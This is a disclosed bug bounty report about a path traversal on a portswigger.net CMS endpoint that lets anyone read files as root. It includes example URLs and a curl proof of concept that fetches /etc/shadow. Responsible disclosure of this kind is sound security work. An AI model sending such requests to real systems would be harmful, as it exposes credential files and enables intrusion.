---
title: "[portswigger.net] Path Traversal al /cms/audioitems"
type: raw-vuln-report
source: hackerone
program: portswigger
platform_id: "2424815"
url: https://hackerone.com/reports/2424815
severity: high
state: closed
published: 2024-04-04
submitted: 2024-03-20
fetched_at: 2026-11-04
immutable: true
---

# [portswigger.net] Path Traversal al /cms/audioitems

## Report Details
- **Report ID**: 2424815
- **URL**: https://hackerone.com/reports/2424815
- **State**: Closed
- **Severity**: high
- **Submitted**: 2024-03-20T07:26:29.063Z
- **Disclosed**: 2024-04-04T14:51:59.272Z

## Reporter
- **Username**: 0xd0m7
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: portswigger

## Vulnerability Information
Prelude.
I wasn't going to report it, I thought it was your laboratory but after my first analysis this seems real.

**Description**
It's detected a path traversal as root user that allows to remote attackers see internal files as root.

`https://portswigger.net/cms/audioitems//etc/networks`
`https://portswigger.net/cms/audioitems//etc/shadow`


**Poc**
`curl -kis "https://portswigger.net/cms/audioitems//etc/shadow"`
{F3132191}

## Impact

Abilit to read internal files as root

## Attachments
- 2.png
